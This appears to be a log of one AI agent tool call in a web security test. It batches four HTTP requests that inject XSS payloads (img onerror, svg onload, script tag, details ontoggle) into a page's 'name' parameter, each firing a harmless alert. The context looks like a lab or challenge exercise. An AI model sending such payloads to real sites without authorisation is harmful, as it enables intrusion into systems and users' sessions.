# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 

## Params

```json
{"@action":"tool_compose","identifier":"batch_html_tag_payloads","next_movements":[{"content":"测试HTML标签注入payload集合","id":"try_html_injection_family","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"img_onerror\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=\u003cimg src=x onerror=alert(String.fromCharCode(88,83,83))\u003e 测试img标签注入\",\"depends_on\":[]},{\"call_id\":\"svg_onload\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=\\\"\u003e\u003csvg/onload=alert(String.fromCharCode(88,83,83))\u003e 测试闭合属性后svg注入\",\"depends_on\":[]},{\"call_id\":\"script_tag\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=\u003cscript\u003ealert(String.fromCharCode(88,83,83))\u003c/script\u003e 测试script标签注入\",\"depends_on\":[]},{\"call_id\":\"details_toggle\",\"tool_name\":\"do_http_request\",\"call_intent\":\"GET /page?name=\\\"\u003e\u003cdetails/open/ontoggle=alert(String.fromCharCode(88,83,83))\u003e 测试details ontoggle\",\"depends_on\":[]}]"}
```

